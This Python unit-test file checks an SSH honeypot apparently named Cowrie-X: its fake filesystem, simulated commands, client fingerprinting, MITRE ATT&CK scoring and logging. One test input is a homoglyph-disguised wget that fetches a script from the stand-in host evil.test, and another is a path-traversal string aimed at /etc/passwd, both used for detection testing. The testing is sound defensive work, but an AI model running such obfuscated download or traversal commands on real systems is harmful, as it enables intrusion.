"""Expanded unit tests covering Cowrie-X commands, VFS, HASSH, MITRE, limits, TTY, and CLI."""

from __future__ import annotations

import json
from pathlib import Path

from cowriex.cli import main as cli_main
from cowriex.commands import CommandAdapter
from cowriex.hassh import HASSHDNA, hassh_action_applies, infer_client_software
from cowriex.mitre import _normalize_homoglyphs, score_command
from cowriex.sensor.limits import ConnectionLimiter
from cowriex.sensor.tty import TTYLogger, detect_fuzz
from cowriex.vfs import VirtualFileSystem


def test_vfs_path_traversal_and_deception_levels() -> None:
    assert VirtualFileSystem.resolve_path("../../../../etc/passwd", "/root") == "/"
    assert VirtualFileSystem.resolve_path("../../../", "/") == "/"
    assert VirtualFileSystem.resolve_path("notes.txt", "/root") == "/root/notes.txt"

    vfs_full = VirtualFileSystem.for_deception("full", seed_canary_keys=True)
    vfs_restricted = VirtualFileSystem.for_deception("restricted", seed_canary_keys=False)
    assert vfs_full.exists("/root/.aws/credentials")
    assert not vfs_restricted.exists("/root/.aws/credentials")


def test_command_adapter_core_linux_commands() -> None:
    vfs = VirtualFileSystem.for_deception("full", seed_canary_keys=True)
    adapter = CommandAdapter(fs=vfs, hostname="prod-node-01", username="root")

    assert "uid=0(root)" in adapter.run("id")
    assert "root" in adapter.run("whoami")
    assert "Linux" in adapter.run("uname -a")
    assert adapter.run("echo hello world").strip() == "hello world"
    assert "prod-node-01" in adapter.run("hostname")
    assert adapter.run("pwd").strip().startswith("/")
    assert adapter.run("ls /etc")
    assert "AKIA" in adapter.run("cat /root/.aws/credentials")


def test_hassh_dna_and_client_inference() -> None:
    dna = HASSHDNA()
    unknown = dna.lookup("00000000000000000000000000000000")
    assert unknown.get("threat_level") in ("unknown", "low", "")

    assert infer_client_software("SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.5")
    assert infer_client_software("SSH-2.0-Go")
    assert not hassh_action_applies("drop", 80, {"threat_level": "low"})
    assert hassh_action_applies("drop", 80, {"threat_level": "critical"})
    assert not hassh_action_applies("monitor", 80, {"threat_level": "critical"})


def test_mitre_homoglyph_normalization_and_empty_input() -> None:
    # Cyrillic 'а' (U+0430) and 'е' (U+0435) normalized to ASCII
    obfuscated = "wg\u0435t http://evil.test/\u0430.sh"
    normalized = _normalize_homoglyphs(obfuscated)
    assert "wget" in normalized
    scored = score_command(obfuscated)
    assert "T1105" in scored["mitre_techniques"]

    empty = score_command("")
    assert empty["risk_score"] == 0
    assert empty["mitre_techniques"] == []


def test_connection_limiter_per_ip_and_total() -> None:
    limiter = ConnectionLimiter(max_total=3, max_per_ip=2)
    assert limiter.acquire_nowait("10.0.0.1") is True
    assert limiter.acquire_nowait("10.0.0.1") is True
    assert limiter.acquire_nowait("10.0.0.1") is False  # per-IP cap hit
    assert limiter.acquire_nowait("10.0.0.2") is True
    assert limiter.acquire_nowait("10.0.0.3") is False  # global cap hit
    limiter.release_nowait("10.0.0.1")
    assert limiter.total == 2


def test_tty_logger_eviction_and_fuzz_detection(tmp_path: Path) -> None:
    tty = TTYLogger("sess-tty-1", max_log_bytes=40, log_dir=tmp_path)
    tty.record_input("id\n")
    tty.record_output("uid=0(root)\n")
    tty.record_output("x" * 35)
    tty.close()

    log_file = tmp_path / "sess-tty-1" / "tty.log"
    assert log_file.exists()
    assert detect_fuzz(b"\x00" * 120, "10.0.0.1") is True
    assert detect_fuzz(b"ls -la /root", "10.0.0.1") is False


def test_cli_version_init_stats_and_replay(tmp_path: Path, capsys) -> None:
    assert cli_main(["version"]) == 0
    assert "cowrie-x" in capsys.readouterr().out

    cfg_out = tmp_path / "demo.yaml"
    assert cli_main(["init-config", "-o", str(cfg_out)]) == 0
    assert cfg_out.exists()
    # Without --force it should refuse overwrite
    assert cli_main(["init-config", "-o", str(cfg_out)]) == 1
    assert cli_main(["init-config", "-o", str(cfg_out), "--force"]) == 0
    capsys.readouterr()  # flush prior init-config stdout

    events = tmp_path / "events.jsonl"
    events.write_text(
        json.dumps({"eventid": "cowriex.session.connect", "session": "s1", "src_ip": "1.2.3.4"}) + "\n",
        encoding="utf-8",
    )
    assert cli_main(["stats", str(events), "--json"]) == 0
    parsed = json.loads(capsys.readouterr().out)
    assert parsed["total_events"] == 1

    tty_file = tmp_path / "tty.log"
    tty_file.write_text("[100.000] IN: whoami\n[100.100] OUT: root\n", encoding="utf-8")
    cast_out = tmp_path / "demo.cast"
    assert cli_main(["replay", str(tty_file), "--asciinema", str(cast_out)]) == 0
    assert cast_out.exists()
